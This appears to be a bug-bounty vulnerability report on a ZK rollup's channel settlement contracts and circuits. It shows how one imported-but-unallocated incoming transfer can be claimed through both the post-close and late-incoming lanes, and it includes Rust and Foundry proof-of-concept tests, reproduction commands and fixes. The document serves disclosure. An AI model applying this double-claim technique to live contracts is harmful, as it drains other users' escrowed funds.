# [Critical] One imported-but-unallocated incoming is paid twice across the post-close and late-incoming lanes

| Field | Value |
| --- | --- |
| Severity | Critical — direct theft of user funds (other channels' escrowed balance) |
| Assets | `contracts/src` — `ChannelSettlementManager`, `CloseFundingMaterializer`, `ChannelSettlementVerifier`; `src/circuits` — `post_close_claim_circuit`, `late_incoming_circuit`, `state_update_verifier` |
| Commit | `8a126b9584c7ec010b18515eb5615dba8fa643f4`; submodule `47cd45fddb4e9d25989b28e4241029f4f9d22f32` |
| Build | `--features authenticated-tail-receive` |
| Attacker | any unprivileged account (the claim lanes are permissionless; the payee is the committed recipient) |

---

## 1. Summary

An inter-channel (C2C) transfer of amount `A` that has been **imported into a channel's fund but not yet
allocated to a balance slot** before the channel closes is payable through two independent L1 lanes:

| | post-close lane | late-incoming lane |
| --- | --- | --- |
| Entry point | `ChannelSettlementManager.submitPostCloseClaim` | `CloseFundingMaterializer.claimLateIncoming` |
| Statement | `PostCloseClaimCircuit::new()` (statement version 2) | `LateIncomingCircuit` = `ReceiveTransfer` + embedded `PostCloseClaimCircuit::new_late_binding()` (statement version 3) |
| Replay guard | `usedSharedNativeNullifiers[keccak(IMCK, closeIntentDigest, incomingTxHash, receiverPkG)]` | `lateReceiveNullifierUsed[channelId][receiveNullifier]` |
| Also writes | `usedWithdrawalNullifiers[sharedNativeNullifier]` (via `_accrueWithdrawal`) | `usedWithdrawalNullifiers[keccak(IMLC, channelId, closeId, receiveNullifier)]` (via `creditLateIncoming → _accrueWithdrawal`) |
| Anchor | manager's immutable `finalizedSettledTxAccumulatorRoot` | `ExtendedPublicState` at `pi[41]`, `pi[41] >= lateBalanceAnchorBlock` |

The two guards are in different domains (`IMCK = 0x494d434b`, `IMLC = 0x494d4c43`, and the receive
nullifier is a `Balance`-tree value), so they can never collide, and **neither lane reads the other's
mapping**. The same `(close, tx, amount, recipient)` is therefore paid twice. The channel's real backing
is `F`; the rollup is debited `F` at materialization and another `A` at the late claim, so the excess `A`
is taken from other channels' escrow.

---

## 2. Background: how an incoming becomes "imported but unallocated"

The protocol splits a C2C credit into two legs (`src/wallet_core.rs:2498-2499`):

> "A built inter-channel credit (LEG B): the import state (`ChannelFund` += amount; unallocated += amount)
> followed by the bundle-apply state (recipient slot += delta; unallocated -= amount)."

**Leg 1 — fund import** (`src/circuits/channel/state_update_verifier.rs:893-935`):

- `channel_fund.amounts[token_slot] += A`
- `unallocated_confirmed_incoming += A`
- the settled-tx accumulator absorbs `unapplied_incoming_leaf(tx_hash)` where
  `unapplied_incoming_leaf(tx_hash) = keccak([IMUI, tx_hash])` (`src/common/balance_state.rs:60-62`,
  `IMUI = 0x494d5549`)
- "Balances are untouched by the import: every slot and counter must be bit-identical."

**Leg 2 — bundle apply** (`src/wallet_core.rs:4605-4635`): `recipient slot += delta`,
`unallocated -= A`, chain unchanged.

Critically, **`receive_transfer_circuit.rs` never references `unallocated_confirmed_incoming`**. The
decrement exists only in the wallet builder, i.e. it is an edit to a state the members sign, not a
circuit constraint. Consequently a state with `unallocated > 0` and a live IMUI leaf is a legitimate,
signable, closable state:

`src/circuits/channel/close_circuit.rs:672-677`:

> "Unallocated incoming funds may close: their IMUI leaves remain in signed H1. The aggregate is still
> authenticated below as part of the signed ChannelState."

So at close: the fund vector `F` **already contains `A`**, `unallocated_confirmed_incoming == A`, and the
IMUI leaf is still present in the signed accumulator root.

---

## 3. Root cause, step by step

### 3.1 Lane 1 pays the unallocated delta

`PostCloseClaimCircuit::new()` = `build(false)` (`src/circuits/channel/post_close_claim_circuit.rs:349-351`).

- `:450-461` — `if !late { incoming_tx_inclusion.verify(&pending_leaf, index, accumulator_root_hash) }`,
  where `pending_leaf = unapplied_incoming_leaf_circuit(incoming_tx_hash)`. This is the only place the
  accumulator is opened, and it is **gated off for the late variant**.
- `:532-559` — the receiver slot leaf (Regev pk digest, all `MAX_CHANNEL_TOKENS` ciphertext digests,
  pending-add counters, and the recipient address) is opened at `receiver_member_index` in the
  H1-committed slot tree.
- `:561-565` — `IMRC_digest(c1, c2) == receiver_delta_digest`, i.e. the decrypted ciphertext is the one
  anchored in the tx leaf.
- `:574-579` — `decryption_core(expose_amount = true)` binds the claim's `amount` to the decrypted
  plaintext.
- `:581-592` — `shared_native_nullifier = keccak([IMCK, close_intent_digest, incoming_tx_hash,
  receiver_pk_g])`.

On L1, `ChannelSettlementManager.sol:1629-1652` checks `Closed`, `closeIntentDigest ==
finalizedCloseIntentDigest`, `tokenSlot < finalizedTokenCount`, registry match, the nullifier is unused,
then `verifier.verifyPostCloseClaim(...)` and `_accrueWithdrawal(tokenIndex, amount, recipient,
nullifier)`.

`_accrueWithdrawal` (`:1663-1671`):

```solidity
if (usedWithdrawalNullifiers[nullifier]) revert NullifierAlreadyUsed();
uint256 total = totalWithdrawn[tokenIndex] + amount;
if (total > finalizedChannelFundAmount[tokenIndex] + lateIncomingFundAmount[tokenIndex])
    revert WithdrawalCapExceeded();
totalWithdrawn[tokenIndex] = total;
usedWithdrawalNullifiers[nullifier] = true;
withdrawalCredits[tokenIndex][recipient] += amount;
withdrawalPayouts[nullifier] = WithdrawalPayout({...});
```

The post-close claim pays `A` out of the cap that already contains `A` — this is the intended way to pay
an unallocated incoming.

### 3.2 Lane 2 pays the same delta again

`PostCloseClaimCircuit::new_late_binding()` = `build(true)` with `statement_version = 3`
(`:355-365`). It drops exactly the accumulator inclusion of `:450-461` and additionally exposes the raw
tx leaf as `q[58..66]` (`:617-619`).

`LateIncomingCircuit::new` (`src/circuits/channel/late_incoming_circuit.rs:110-188`):

- `receive = ReceiveTransferTarget::new(&mut b, &balance_vd.common, spend_vd)` — a real receive step;
- `binding = add_proof_target_and_verify(binding_vd, &mut b)` — the version-3 statement;
- `b.connect(q[57], three)` — the embedded statement must be version 3 (`:131`);
- `b.connect(q[8], previous.pis.channel_id.value)` — same channel (`:132`);
- `b.connect(q[56], receive.transfer_witness.transfer.token_index)` — same token (`:133`);
- `Bytes32Target::from_slice(&q[58..66]).connect(&mut b, receive.transfer_witness.transfer.aux_data)` —
  the tx leaf of the binding proof must equal the receive's `aux_data` (`:134-135`);
- `amount[..6] == 0`, `amount[6] == q[38]`, `amount[7] == q[39]` — the receive amount equals the
  decrypted delta (`:137-142`);
- `receive.new_full_pis.pis.public_state.connect(&mut b, &extended.inner)` — the anchor state is the
  receive's new public state;
- PIs: `[q[8] channel, q[0..8] closeIntentDigest, q[40..48] finalBalanceStateH1, prev, next, root,
  extended.block_number, receive_nullifier, q[25..30] recipient, q[56] token, q[38..40] amount, 1]`.

**Nothing here requires the delta to be not-yet-imported.** The receive relation is precisely satisfiable
for an imported-but-unallocated delta: the transfer is in the block's tx tree, the sender's balance proof
and spend proof are public block artifacts, and the receiver's previous balance commitment is the one the
backing proof attested.

On L1, `CloseFundingMaterializer.sol:482-525`:

- `:484` manager bound; `:486-488` closed + materialized exit;
- `:490-494` 59-limb vector, every limb `< 2^32` except the block number, `pi[58] == 1`;
- `:495-497` `pi[0] == channelId`, `pi[1..9] == materializedChannelExit`, `pi[9..17] ==
  manager.finalizedBalanceStateH1()`, `pi[17..25] == lateBalanceStateCommitment[channelId]`;
- `:498` `rollup.isFinalizedStateRoot(pi[33..41])`;
- `:499-500` `pi[41] >= lateBalanceAnchorBlock[channelId]` and `pi[41] <= latestFinalizedBlockNumber` —
  **a floor, not a strict lower bound above the close block**;
- `:501-502` `lateReceiveNullifierUsed[channelId][nullifier]` unused;
- `:503-513` recipient, registered token, nonzero amount;
- `:514-518` `next != previous`, then consume the nullifier and advance the cursor;
- `:521` `rollup.creditChannelExit(address(manager), tokenIndex, amount)` — a fresh escrow debit;
- `:522-523` `claimKey = keccak(abi.encodePacked(bytes4(0x494d4c43), channelId, closeId, nullifier))` →
  `manager.creditLateIncoming(tokenIndex, amount, recipient, claimKey)`.

`creditLateIncoming` (`ChannelSettlementManager.sol:1656-1661`) raises the cap and creates the payout:

```solidity
lateIncomingFundAmount[tokenIndex] += amount;
_accrueWithdrawal(tokenIndex, amount, recipient, claimKey);
```

### 3.3 Why every existing defence fails

| Defence | Why it does not apply |
| --- | --- |
| Nullifier single-use | The two lanes key on different values and neither consults the other's mapping. `usedWithdrawalNullifiers` is written twice with different keys, so the cross-check at `ChannelSettlementManager.sol:1642` (`usedWithdrawalNullifiers[n]`) can never see the other lane's entry. |
| Withdrawal cap | `2A <= F + A` holds whenever `A <= F`, and `A` is part of `F` by construction. The late lane *raises* the cap by the same `A` it pays. |
| `receivedChannelFunds` ceiling | `_pullChannelFunds` pulls exactly `cap - received`, so the extra `A` is pulled from the rollup's pooled escrow. The per-channel ceiling is satisfied; the global `totalEscrowed` / `escrowedByToken[t]` is over-debited. |
| Finalized accumulator immutability | Helps the attacker: the post-close proof is against an immutable root, so the late claim cannot invalidate it. |
| Close-vs-burn ordering (`processedSendBlockNumber >= lastPostedBlock`) | Only ensures the close processed every **posted** send; it says nothing about a received-but-unallocated import. |
| `close_asset_backing` | Proves `fund vector == asset tree`; the unallocated amount is inside the fund vector, which is exactly why both lanes can pay it. |
| `verify_regev_pk_root`, slot-leaf inclusion, recipient binding | All satisfied by the honest witness — they authenticate the object, not the single-payment property. |

---

## 4. Impact

For one imported-but-unallocated incoming of `A` on a channel whose real backing is `F`:

```text
post-close claim : totalWithdrawn = A         (<= F)
late claim       : lateIncomingFundAmount += A ; totalWithdrawn = 2A  (<= F + A)
rollup debits    : F (materializeSignedHead) + A (creditChannelExit)  = F + A
real backing     : F
```

The excess `A` is drawn from `totalEscrowed` / `escrowedByToken[t]`, i.e. from other channels' at-rest
funds. Later legitimate `withdrawNative` / `withdrawERC20` / manager pulls revert on the underflow guard
in `_creditNativeEscrow` / `_creditTokenEscrow` (`IntmaxRollup.sol:871-879`). This is direct theft of user
funds, not a liveness issue, and it is bounded only by the rollup's TVL.

---

## 5. Proof of Concept

### 5.1 Layer A — cryptographic statements (Rust, real proofs, no mocks)

Test: `src/circuits/balance/receive_transfer_circuit.rs::tests::late_incoming_composes_real_receive_and_recipient_binding`
(the repository's existing cross-lane composition test) with added assertions. Only `#[cfg(test)]` code
is added; no in-scope circuit, verifier or contract is modified.

```rust
// PoC: the SAME witness proves the version-2 post-close statement too, so both L1
// lanes accept the same (close, tx, amount) while keying on different nullifiers.
let v2 = PostCloseClaimCircuit::<F, C, D>::new();
let v2_proof = v2.prove(&binding_witness).unwrap();
v2.data.verify(v2_proof.clone()).unwrap();
let two = <F as plonky2::field::types::Field>::from_canonical_u64(2);
let three = <F as plonky2::field::types::Field>::from_canonical_u64(3);
assert_eq!(v2_proof.public_inputs[57], two, "v2 statement version");
assert_eq!(binding_proof.public_inputs[57], three, "v3 statement version");
for offset in [0usize, 1, 2, 3, 4, 5, 6, 7, 8, 9, 17, 25, 30, 38, 39, 56] {
    assert_eq!(
        v2_proof.public_inputs[offset], binding_proof.public_inputs[offset],
        "lane statements must agree on limb {offset}"
    );
}
// The two lanes key their L1 replay guards on DIFFERENT values.
let shared_native = &v2_proof.public_inputs[30..38];
let receive_nullifier = &proof.public_inputs[42..50];
assert_ne!(shared_native, receive_nullifier, "the two lanes must not share a nullifier");
```

Limb map used above: `0..8` closeIntentDigest, `8` channelId, `9` incomingTxHash, `17` receiverPkG,
`25` recipient, `30..38` sharedNativeNullifier, `38..40` amount, `56` tokenIndex, `57` statement version
(`_expectedPostCloseClaimLimbs`, `ChannelSettlementVerifier.sol:539-567`; late PI layout,
`late_incoming_circuit.rs:160-180`).

Result:

```
test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 843 filtered out; finished in 354.40s
```

### 5.2 Layer B — on-chain accounting (Foundry, production contracts)

`contracts/test/PoC_DoubleClaim.t.sol` extends the repository's own `LateIncomingLifecycleTest` harness:
production `ChannelSettlementManager`, `CloseFundingMaterializer`, real escrow ledger and real
`ChannelSettlementVerifier`; only the pinned MLE adapters are `MockPinnedMleVerifierV2`, the convention
every existing test in that suite uses.

```solidity
function test_sameIncomingIsPaidByBothLanes() public {
    uint64 A = 7;
    bytes32 txHash = keccak256("poc incoming tx");
    bytes32 receiverPkG = keccak256("poc receiver key");
    address who = alice;
    uint32 asset = 0;

    bytes32 closeId = manager.finalizedCloseIntentDigest();
    bytes32 sharedNative =
        keccak256(abi.encodePacked(bytes4(0x494d434b), closeId, txHash, receiverPkG));

    // Lane 1: version-2 post-close statement.
    uint256[] memory pi = new uint256[](58);
    _word(pi, 0, closeId);
    pi[8] = uint32(CHANNEL_ID);
    _word(pi, 9, txHash);
    _word(pi, 17, receiverPkG);
    for (uint256 i; i < 5; ++i) pi[25 + i] = uint32(uint160(who) >> (128 - 32 * i));
    _word(pi, 30, sharedNative);
    pi[38] = uint64(A) >> 32;
    pi[39] = uint32(A);
    _word(pi, 40, manager.finalizedBalanceStateH1());
    _word(pi, 48, manager.finalizedSettledTxAccumulatorRoot());
    pi[56] = asset;
    pi[57] = 2;

    uint256 creditsBefore = manager.withdrawalCredits(asset, who);
    manager.submitPostCloseClaim(
        ChannelSettlementManager.PostCloseClaim({
            closeIntentDigest: closeId, incomingTxHash: txHash, receiverPkG: receiverPkG,
            recipient: who, amount: A, tokenIndex: asset
        }), abi.encode(pi));
    assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, A, "lane 1 paid A");

    // Lane 2: late incoming for the SAME tx and amount.
    bytes32 prev = materializer.lateBalanceStateCommitment(uint32(CHANNEL_ID));
    bytes32 receiveNullifier = keccak256("poc receive nullifier");
    assertTrue(receiveNullifier != sharedNative, "lanes must key on different values");
    materializer.claimLateIncoming(
        manager, _proof(prev, keccak256(abi.encode(prev, "poc")), receiveNullifier, who, asset, A));

    assertEq(manager.withdrawalCredits(asset, who) - creditsBefore, 2 * A, "lane 2 paid A again");
    assertEq(manager.lateIncomingFundAmount(asset), A, "cap was raised by the late lane");
    assertEq(manager.totalWithdrawn(asset), 2 * A, "two payouts for one incoming");
}
```

Result:

```
[PASS] test_sameIncomingIsPaidByBothLanes() (gas: 501410)
Suite result: ok. 10 passed; 0 failed; 0 skipped; finished in 264.06ms
```

---

## 6. Reproduction

```
git clone https://github.com/immunefi-team/audit-comp-intmax-v3-zkp
cd audit-comp-intmax-v3-zkp
git checkout 8a126b9584c7ec010b18515eb5615dba8fa643f4
git submodule update --init --recursive
# apply the test-only patch (28 added lines in the #[cfg(test)] module of
# src/circuits/balance/receive_transfer_circuit.rs) and copy contracts/test/PoC_DoubleClaim.t.sol
cargo test --release --features authenticated-tail-receive --lib \
  late_incoming_composes_real_receive_and_recipient_binding -- --nocapture
#   -> test result: ok. 1 passed; 0 failed; finished in 355.09s   (clean clone, x86_64)
cd contracts && bash ../.agents/bin/forge-pinned test --match-path "test/PoC_DoubleClaim.t.sol" -vv
#   -> [PASS] test_sameIncomingIsPaidByBothLanes()
```

Machine requirement: the Rust test needs ~30 GB RAM and 20-40 GB is the documented range for circuit PoCs.

---

## 7. Remediation

**Primary — one canonical claim identity, consulted by both lanes.**

```solidity
// manager
mapping(bytes32 => bool) public claimedIncoming;   // key = keccak(channelId, incomingTxHash, receiverPkG)
// in submitPostCloseClaim:  if (claimedIncoming[k]) revert NullifierAlreadyUsed(); claimedIncoming[k] = true;
// in claimLateIncoming (via creditLateIncoming): same check on the same k
```

The identity must be reachable from the late statement: `q[58..66]` (the tx leaf) is already inside the
binding PIs but only `receive_nullifier` reaches the 59-limb late statement, so the tx-leaf hash (or the
`incomingTxHash`) must be surfaced there and bound on L1.

**Alternative — exclude already-imported deltas from the late lane.** Require the receive to fail when
the IMUI leaf is present in the finalized accumulator while `unallocated_confirmed_incoming >= amount`
covers it, or require `pi[41]` to be strictly greater than the close state's block.

**Defence in depth.** Bind the post-close lane's `amount` to `unallocated_confirmed_incoming`
(the circuit never references it today), so a delta that is already allocated cannot be claimed through
the post-close lane either.

---

## 8. Eligibility

- **In scope**: assets 1 (`contracts/src`) and 2 (`src/circuits`).
- **Not a known issue**: KI-02's "late-incoming cursor stall" is a shared-cursor liveness defect; KI-09 is
  about deployment-time pinning of the adapter; KI-13's "post-close withdrawal liveness" is unrelated.
- **Not intended behaviour**: absent from the "Intended behaviour" list (which does cover "withdrawals are
  accepted against any finalized root; nullifiers prevent double spending" — here the nullifiers do **not**
  prevent it, because the two lanes use different ones).
- **Not an internal-review root cause**: `doc/tasks/phase-b-claims-threat-model.md` analyses double claiming
  *inside* the post-close lane (its nullifier #8) and predates the late-incoming lane; no cross-lane
  argument exists anywhere in `doc/audit` or `mle/audit`.
- **Explicitly flagged by the project as under-tested**: the scope page's "Code with limited testing or
  review (in scope)" lists "The late-incoming adapter has no cross-lane real-proof tests (design spec
  §2.8)", and states that a valid bug found there is rewarded at full severity.
